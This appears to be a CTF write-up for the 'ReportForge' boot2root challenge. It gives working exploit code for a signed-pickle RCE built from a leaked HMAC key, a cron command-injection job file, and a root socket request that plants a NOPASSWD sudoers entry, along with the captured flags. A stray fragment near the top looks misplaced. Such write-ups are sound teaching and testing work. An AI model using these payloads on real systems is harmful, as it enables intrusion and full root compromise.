# ReportForge

**Event:** bi0sCTF 2026
**Category:** Misc
**Flag:** `bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}`

---

`setpriv` as `www-data`). Boot2root, two flags.

## Summary

ReportForge is a small SQLite-backed report portal, and the intended path runs straight out of
its own source. The app exposes `/.git/` over HTTP, so a dumb-object dump hands back `app.py`,
and `app.py` has the HMAC key for its report-backup format committed in plaintext. The backup
importer checks that HMAC and then calls `pickle.loads` on the same bytes with no guard, so
knowing the key is enough to send a pickle that executes. That gives code execution as
`www-data`, which is also a member of the spool group for `/var/spool/reportforge`. A cron job
runs a queue processor as `analyst` and interpolates an attacker-chosen filename unquoted into
`sh -c`, so a dropped job file gets me a shell as `analyst`. Finally, `analyst` can talk to a
root daemon on `/run/reportd.sock` that writes any file it is told to, so I plant a sudoers
entry and read `/root/root.txt`.

## Solution / Exploit

### Step 1 - read the source out of `/.git/`

The app serves its own git directory (`app.py:267`):

```python
@app.route("/.git/<path:filename>")
def git_files(filename):
    if ".." in filename:
        abort(404)
    gitdir = os.path.realpath(os.path.join(REPO_DIR, ".git"))
    rp = os.path.realpath(os.path.join(gitdir, filename))
    if rp.startswith(gitdir + os.sep) and os.path.isfile(rp):
        return send_file(rp)
    abort(404)
```

`GET /.git/HEAD` returns `ref: refs/heads/master`, `GET /.git/refs/heads/master` returns the
single commit, and the loose objects are all reachable. `work/gitdump.py` walks commit to tree
to blobs with nothing but `urllib` and `zlib`, and recovers `app.py` plus every template.

### Step 2 - the key is in the source

```python
SECRET_KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"
```

The backup format is a hex HMAC-SHA256 of the raw pickle, a dot, then base64 of the pickle:

```python
def _sign(raw):
    return hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()

content = f"{_sign(raw)}.{blob}"
```

A genuine export of report 1 confirms the exact wire shape (`work/exp1.rfbak`, 197 bytes):

```
f83a41f361233b9a4144e0a87b3a938c4b70b6b5c53222f817649f2f81bcb8f2.gASVVgAAAAAAAAB9lCiMBXRpdGxl...
```

The importer verifies that signature and then unpickles the same bytes
(`app.py:251-254`):

```python
if not hmac.compare_digest(sig, _sign(raw)):
    flash("Invalid backup signature.")
    return render_template("import_report.html", user=user)
data = pickle.loads(raw)
```

The signature protects integrity against an attacker who does *not* know the key. Since the key
is in the repo, it protects nothing, and the unguarded `pickle.loads` is the execution sink.

### Step 3 - signed-pickle RCE as `www-data`

I wrote `work/exploit.py` to build a pickle whose `__reduce__` returns
`(eval, (expr,))`, where `expr` runs the command and hands back a real dict so the app stores
it as a report I can read back:

```python
run = ("(r:=__import__('subprocess').run(['/bin/sh','-c',"
       + repr(cmd) +
       "],capture_output=True,text=True))")
expr = ("{'title':'pwn','body':"
        "(" + run + ", r.stdout + r.stderr)[1]"
        ",'tags':''}")

class Exploit:
    def __reduce__(self):
        return (eval, (expr,))

raw = pickle.dumps(Exploit(), protocol=4)
sig = hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()
blob = f"{sig}.{base64.b64encode(raw).decode()}".encode()
```

Using `builtins.eval` rather than `os.system` matters: unpickling yields a dict with the
`title`/`body`/`tags` keys the insert expects, so the command output lands in the report body
and comes back out of `/report/<id>`. `subprocess.run` (not `check_output`) means a non-zero
exit does not raise. The app renders the body in a `<div class="card"
style="white-space:pre-wrap;">`, which is where the client reads it from. `python3 exploit.py
--local` self-tests the signature and the unpickle offline before any network call. On the box:
`id` -> `uid=33(www-data)`.

### Step 4 - `www-data` to `analyst` via cron string injection

`/etc/cron.d/reportforge` runs, every minute, as the analyst account:

```
* * * * * analyst /opt/reportforge/bin/process-queue.sh
```

The script copies a rendered report into the analyst export directory, and takes the
destination name from a job file with no quoting inside the `sh -c`:

```sh
name=$(grep '^output_name:' "$job" | cut -d: -f2- | sed 's/^[[:space:]]*//')
sh -c "cp $RENDERED/$rid.html $EXPORTS/$name.rfbak 2>/dev/null"
```

`$name` is attacker-controlled and sits unquoted inside a shell string, so it is a command
injection. The spool directory `/var/spool/reportforge` is `analyst:www-data drwxrwx---`, and
`www-data` is the shell I already have, so I can drop a job file:

```
report_id: 1
output_name: x;sh /tmp/rf_pwn.sh;#
```

`work/rf_pwn.sh` then runs as `analyst` within a minute and stages the next step.

### Step 5 - `analyst` to root via `reportd`

`/usr/local/sbin/reportd` is a root-owned, world-readable, not-stripped ELF started by
`/entrypoint.sh`. It binds a unix socket and handles exactly one command. The strings and the
disassembly make the protocol plain:

```
strcmp:  ... then cmp DWORD PTR [rbp-0x34], 0x3e9     ; 0x3e9 == 1001
strings: "WRITE", "/run/reportd.sock", "DENIED: not authorized", "do_write", "reportd.c"
```

The message is `<uid>|WRITE|<path>|<data>`. The first token must equal `1001` (the
`reportadmin` uid), the second must be `WRITE`, and then `do_write()` does
`fopen(path,"w")` followed by `fputs(data)` as root. There is no peer-credential check and no
path allow-list.

As `analyst` (who has access to `/run/reportd.sock`, `root:analyst 0660`) I write a sudoers
drop-in:

```python
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/reportd.sock")
s.sendall(b"1001|WRITE|/etc/sudoers.d/rfpwn|analyst ALL=(ALL) NOPASSWD: ALL\n")
```

Then `sudo -n id` returns `uid=0(root)`. The user flag is at `/home/analyst/user.txt`
(readable once I am `analyst`), and the root flag falls out of `sudo -n cat /root/root.txt`:

```
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}   # /home/analyst/user.txt
bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}   # /root/root.txt
```

`work/rf_all.sh` re-plants the sudoers entry through `reportd`, reads `/root/root.txt`, and
dumps its exact bytes plus sha256; it also plants a root `/etc/cron.d/rfpwn` as an independent
copy channel. `/entrypoint.sh`, read after root, confirms the shape:

```sh
/usr/local/sbin/reportd &
cron
exec setpriv --reuid www-data --regid www-data --init-groups \
     env RF_DB=... RF_REPO=/opt/reportforge python3 /opt/reportforge/app.py
```

## Flag(s)

```
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}   # user  - /home/analyst/user.txt
bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}   # root  - /root/root.txt
```

Both files carry a trailing newline; the flag itself is the `bi0sctf{...}` token.

## Notes / Pitfalls

**The flags are static but the instance has to be alive at submit time.** The instance is a
deployment, not a downloadable artifact, so if the slot is torn down before the flag is
submitted, there is nothing to submit against. Read the flag from the running host, not from
local notes.

**A decoy env var.** The app process environment carries a 64-byte `SUBMISSION_ENDPOINT`. It is
never referenced anywhere in `app.py`, so it is not part of the path. The genuine privilege
information was the group membership on the spool directory and the root `reportd` socket, not
the environment.

**Signature verification is not a real control here.** Tested directly: uploading `garbage`
(`work/bad.rfbak`) is rejected by the importer's signature check. That is the trap. The check
is real, but a signed format is only as strong as the secrecy of the key, and the key is
committed. The moment the source is public, the HMAC step is decoration and the only thing left
guarding the `pickle.loads` is a comparison against a value an attacker can compute.

**Why the pickle works but a plain report body cannot.** Creating a report through the UI
stores text and never unpickles it; only the import path deserialises, so the whole chain
depends on reaching `/report/import` as an authenticated user. The import endpoint requires
`current_user()`, so I registered an account first and used it for every request.

**Things to look for on this kind of box, in order.** Exposed `/.git/` (source and secrets),
source-hardcoded keys feeding a deserialiser, an unquoted variable in a `sh -c` run by a cron
job, a group-shared spool directory, and a root daemon listening on a unix socket whose peer
credentials nobody checks. Any one of the last four is enough on its own if the app did not hand
over the key.

## Artifacts in this folder

| Path | What |
|---|---|
| `work/exploit.py` | Signed-pickle RCE client (`--local` self-test, `<url> <cmd>`, `<url> --flag`) |
| `work/gitdump.py` | Dumb-HTTP loose-object dumper that recovers `app.py` |
| `work/gitdump/files/` | Recovered `app.py` and all templates |
| `work/rf_pwn.sh`, `work/rf_stage2.sh`, `work/rf_all.sh`, `work/rf_analyst2.sh` | analyst-stage scripts: plant sudoers via `reportd`, read root flag and entrypoint |
| `work/reportd`, `work/reportd.b64` | The root daemon binary pulled over the RCE |
| `work/exp1.rfbak`, `work/exp1.hdr` | A genuine `.rfbak` export and its response headers |
| `work/bad.rfbak` | The `garbage` upload that the signature check rejects |
| `work/flag.live.txt`, `work/flag.user.txt`, `work/flags_all.txt` | Exact flag bytes |
| `challenge.json`, `chall-info.txt` | Platform metadata |
